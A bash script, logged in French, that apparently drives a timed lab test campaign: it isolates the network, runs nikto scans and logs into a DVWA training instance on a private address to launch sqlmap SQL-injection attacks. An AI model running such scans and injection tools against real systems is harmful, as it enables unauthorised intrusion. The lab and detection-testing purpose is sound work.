#!/bin/bash
LOG=/home/kali/registre_tests_2.log; T=192.168.10.20
ts(){ date '+%Y-%m-%d %H:%M:%S %Z'; }
echo "== Debut campagne 2 $(ts)" > $LOG
echo kali | sudo -S nmcli device disconnect eth0 >/dev/null 2>&1; sleep 15
echo "[S2b] DEBUT $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: nikto -h http://$T/dvwa/ -useragent 'Mozilla/5.00 (Nikto/2.6.1) (Evasions:None) (Test:000000)'" >> $LOG
timeout 600 nikto -h http://$T/dvwa/ -useragent 'Mozilla/5.00 (Nikto/2.6.1) (Evasions:None) (Test:000000)' >> $LOG 2>&1
echo "[S2b] FIN $(ts) epoch=$(date +%s)" >> $LOG; sleep 45
echo "[S2c] DEBUT $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: nikto -h http://$T/dvwa/   (UA aleatoire par defaut)" >> $LOG
timeout 600 nikto -h http://$T/dvwa/ >> $LOG 2>&1
echo "[S2c] FIN $(ts) epoch=$(date +%s)" >> $LOG; sleep 45
rm -f /tmp/cj; TOK=$(curl -s -c /tmp/cj http://$T/dvwa/login.php | grep -o "user_token' value='[a-f0-9]*" | sed "s/.*value='//")
curl -s -b /tmp/cj -c /tmp/cj -o /dev/null -d "username=admin&password=password&Login=Login&user_token=$TOK" http://$T/dvwa/login.php
SID=$(grep PHPSESSID /tmp/cj | awk '{print $7}')
echo "[S3b] DEBUT $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: sqlmap -u \"http://$T/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit\" --batch --cookie=\"PHPSESSID=<session>; security=low\"" >> $LOG
timeout 600 sqlmap -u "http://$T/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" --batch --cookie="PHPSESSID=$SID; security=low" >> $LOG 2>&1
echo "[S3b] FIN $(ts) epoch=$(date +%s)" >> $LOG
echo kali | sudo -S nmcli device connect eth0 >/dev/null 2>&1
echo "== Fin campagne 2 $(ts) - NAT reconnectee" >> $LOG; echo DONE >> $LOG
